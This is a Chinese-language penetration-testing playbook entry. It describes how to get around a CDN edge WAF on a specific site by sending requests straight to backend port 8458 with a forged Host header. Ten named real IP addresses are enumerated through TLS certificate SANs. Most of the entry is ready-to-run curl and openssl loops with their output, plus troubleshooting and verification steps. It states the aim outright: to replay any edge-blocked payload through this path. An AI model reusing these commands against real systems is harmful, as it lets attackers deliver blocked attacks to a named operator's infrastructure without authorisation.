# 站群 8458（scene=1）免极星云边缘 WAF 投递面 —— 横向扩展到 10 个节点

## 0. 一句话结论

主站 443 前置极星云 CDN/WAF（X-Forwarded-For 单变量即触发 HTTP 608 拦截页），
而后端 openresty 在 **8458 端口** 对公网直听 **scene=1** 业务面：
带上 `Host: <scene=1 域名>` + 任意 XFF，请求就逐字节回主站的正常业务包络（200 / 3316B / md5=2b6b0b17e9c490950df9aa2c4526f14e），
正文「极星」命中 0。10 个节点（38.55.208.4/.13/.15/.16/.17/.18/.19、38.55.209.5、38.55.210.5、38.55.211.4）
全部一致 ⇒ **同一后端 + 完全不经边缘 WAF**，得到 10 个可互换的免 WAF 投递节点。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 已知信息 | scene=1 的 vhost 域名（本例 `781ksj.1220030.com`）；已知任一部署节点的 8458 可连 |
| 网络 | 测试机可直连目标 `:8458`；**必须 `curl --noproxy '*'`**（走代理会改 SNI/出口 → 假阴性） |
| 凭据 | 无。零 Cookie / 零 Authorization / 零 token，全部只读 GET |
| 速率 | 串行，间隔 ≥1.3s；单发超时 ≥10s |
| 协议 | `https://<IP>:8458/...`（SNI=IP 无妨，后端按 **Host 头** 路由）；`--http1.1` |

> **与 kb#940 的关键差异（混用必踩坑）**
> - kb#940：`8457` 端口 = **scene=3**，**必须不带 Host**（带 Host 全部 502）
> - 本条：`8458` 端口 = **scene=1**，**必须带 Host** 才路由到业务面
> - 交叉组合一律 `502 / 524B / md5=7418cbee`，容易被误读成"节点不可用"

## 2. 资产扩面：用 TLS 证书 SAN 找同一套部署的其它节点

证书 CN 随节点变化，但 SAN 就是一张部署清单；三张证书要合起来看才完整：

```bash
for p in 8447 8457 8458; do
  echo | openssl s_client -connect 38.55.208.4:$p -servername 38.55.208.4 2>/dev/null \
    | openssl x509 -noout -subject -ext subjectAltName
done
```

实测清单（去重后新 IP 共 **10 个**）：

| 端口 | CN | SAN |
|---|---|---|
| 8447 | 38.55.208.4 | 208.4 / 209.5 / 210.5 / 211.4 |
| 8458 | 38.55.208.13 | 208.13 / 208.15 / 208.16 / 208.17 / 208.18 / 208.19 |
| 8457 | 38.55.209.13（已知节点） | 209.13 / 210.13 / 211.13 |

> 注意：历史记录里「11 个」是未去重的口径，实际新 IP 为 **10 个**。
> 443 端口对这 10 个 IP 用 `-servername 781ksj.1220030.com` 全部 `rc=1 tlsv1 unrecognized name:SSL alert number 112`
> ⇒ 证书 SAN 只扩出 IP，没有扩出新的 server_name。

## 3. 阳性对照（必须先做，否则整条链不可信）

```bash
MAIN=781ksj.1220030.com
UK='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# A) 带 XFF → 边缘拦截
curl -sk --http1.1 -A "$UK" -H "X-Forwarded-For: 127.0.0.1" \
     "https://$MAIN/api/config/system" -o main_xff.bin -w '%{http_code} %{size_download}\n'
#    → HTTP 608 / 2779B（同族历史记录 2778B，逐字节差异正常）/ body 含「极星」

# B) 不带 XFF → 正常业务（基线）
curl -sk --http1.1 -A "$UK" "https://$MAIN/api/config/system" -o main_base.bin -w '%{http_code} %{size_download}\n'
md5sum main_base.bin
#    → HTTP 200 / 3316B / md5=2b6b0b17e9c490950df9aa2c4526f14e
```

**判据**：608 由 XFF 单变量触发（A vs B 只差一个头）⇒ 边缘 WAF 存在且该载荷被拦。

## 4. 决定性对照：10 个节点 8458 全部 WAF-free 且同一后端

```bash
IPS=(38.55.208.4 38.55.208.13 38.55.208.15 38.55.208.16 38.55.208.17 \
     38.55.208.18 38.55.208.19 38.55.209.5 38.55.210.5 38.55.211.4)

for ip in "${IPS[@]}"; do
  curl -sk --noproxy '*' --http1.1 -A "$UK" \
       -H "Host: $MAIN" -H "X-Forwarded-For: 127.0.0.1" \
       "https://$ip:8458/api/config/system" -o "n_$ip.bin" \
       -w "$ip %{http_code} %{size_download} "
  md5sum "n_$ip.bin" | cut -d' ' -f1
  grep -c '极星' "n_$ip.bin"      # 期望 0
  sleep 1.3
done
```

实测回显（10/10 完全一致）：

```
38.55.208.4   200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.208.13  200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.208.15  200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.208.16  200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.208.17  200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.208.18  200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.208.19  200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.209.5   200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.210.5   200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
38.55.211.4   200 3316 2b6b0b17e9c490950df9aa2c4526f14e  极星 0
```

**为什么这个 md5 有说服力**：它与主站**不带 XFF 时**的正常业务包络逐字节相同。
也就是说，同一个会让边缘返回 608 的请求，换到 8458 就得到了"和正常用户一模一样"的响应 ⇒ 不是伪装页、不是降级页。

## 5. 排除伪造页 / 缓存页（同后端交叉验证）

在 `38.55.208.4:8458` 与已知后端节点（如 `38.55.209.13:8458`）上跑同一组业务路径：

| 路径 | 期望 | 含义 |
|---|---|---|
| `/api/config/virtual_currency` | 200 / 5774B，两边同 md5 | 静态配置同源 |
| `/cms/forum` | 200 / 6329B，两边同 md5 | 另一业务族同源 |
| `/api-aty/actuator` | 200 / 343B，`_links` 仅 self/health/health-path/info | Spring Boot 子应用暴露面一致 |
| `/api/activity/list` | 200 / 33570B / md5=b5500637 | **实时业务数据**，与历史基线一致 ⇒ 活后端，非缓存快照 |

实时接口在 `38.55.208.4` 与 `38.55.211.4` 两者返回同 md5 ⇒ 后端是活的同一套。

## 6. 界定影响上界（别把 WAF 投递面说成鉴权绕过）

```bash
# 假叶子：/api 的统一鉴权过滤器在新节点照常生效
curl -sk --noproxy '*' --http1.1 -H "Host: $MAIN" \
     "https://38.55.208.4:8458/api/zzz_probe_1847" -w '\n%{http_code} %{size_download}\n'
#   → 200 / 86B / md5=288a55e18f9b874be527e5e8838bd39a（统一 401 包络，10/10 一致）

# actuator / api-docs 都不是真的
curl -sk --noproxy '*' --http1.1 -H "Host: $MAIN" "https://38.55.208.4:8458/actuator"    -o act.bin
curl -sk --noproxy '*' --http1.1 -H "Host: $MAIN" "https://38.55.208.4:8458/v3/api-docs" -o docs.bin
#   → 两者 200 / 104526B / md5=46f7aae8 = SPA 兜底页（不是 actuator，无 env 可读）
```

全部落盘体 grep `userId|orderNo|balance|secret|redis` → 命中 0。

**结论**：本缺陷只提供 **WAF 投递面**（可以拿任意被边缘规则拦住的 payload 换这条路重放），
**不提供鉴权豁免**，因此定级 medium，与同族 8457 条目一致。

## 7. 端口 / vhost 分工矩阵

```bash
S3=nqi9fjdkc.39qiusu.cc
for p in 8457 8447 8458; do
  for h in "$MAIN" "$S3"; do
    curl -sk --noproxy '*' --http1.1 -H "Host: $h" \
         "https://38.55.208.4:$p/api/config/system" -o mix.bin \
         -w "port=$p host=$h %{http_code} %{size_download} "
    md5sum mix.bin | cut -d' ' -f1
  done
done
```

| 端口 | Host | 结果 |
|---|---|---|
| 8458 | scene=1 (`781ksj...`) | 200 / 3316B / `2b6b0b17` |
| 8458 | scene=3 (`nqi9fjdkc...`) | 502 / 524B / `7418cbee` |
| 8457 / 8447 | scene=3 (`nqi9fjdkc...`) | 200 / 4668B / `d881b5cd` |
| 8457 / 8447 | scene=1 (`781ksj...`) | 502 / 524B / `7418cbee` |

⇒ 两套 vhost 按端口**严格隔离**，无第三后端、无新 scene。做这条时若只测一个端口很容易得出"整站都绕过了"的错误结论。

## 8. 证伪条件（自查）

1. 主站 443 带 XFF **不返回 608**，或 body 不含「极星」⇒ 该站没有此边缘 WAF，本条不适用。
2. 任一节点 8458 带 `Host+XFF` 返回 **608/403 拦截页**，或响应体「极星」命中 **>0** ⇒ 「免 WAF」对该节点不成立（把该 IP 剔除即可，不影响其余节点）。
3. 节点返回的 md5 **不等于主站不带 XFF 的基线** ⇒ 不是同一后端，可能是另一套部署或伪装的兜底页。

实测三条均不成立：主站对照稳定 608/2779B 含「极星」；10 节点稳定 200/3316B/md5=2b6b0b17 且「极星」= 0。

## 9. 失败常见原因（踩过）

| 现象 | 根因 |
|---|---|
| 000 / 超时 | 走了环境代理或平台 mitm 出口；必须 `--noproxy '*'` |
| 502 / 524B / `7418cbee` | Host 与端口不匹配（最常见：拿 scene=3 的域名打 8458） |
| 404 / 默认页 | 忘了带 `Host: <scene=1 域名>` |
| 30x 跳转 | 用了 `http://`，改 `https://` |
| 全部被拦 608 | 打的是主站 443 而不是节点 8458 |
| 时快时慢/偶发失败 | 串行间隔不足或客户端超时 <10s |

## 10. 护栏（本次实际遵守）

- 全程零 Cookie / 零 Authorization / 零 token，只读 GET + openssl 握手。
- 端口面只验 443 / 8447 / 8457 / 8458 四个；未扫其它端口。
- 未做任何凭据尝试；未写任何数据；未提交订单或资金动作。
- 证书内出现的其它域名不解析、不连接，仅作 Host 头字符串使用。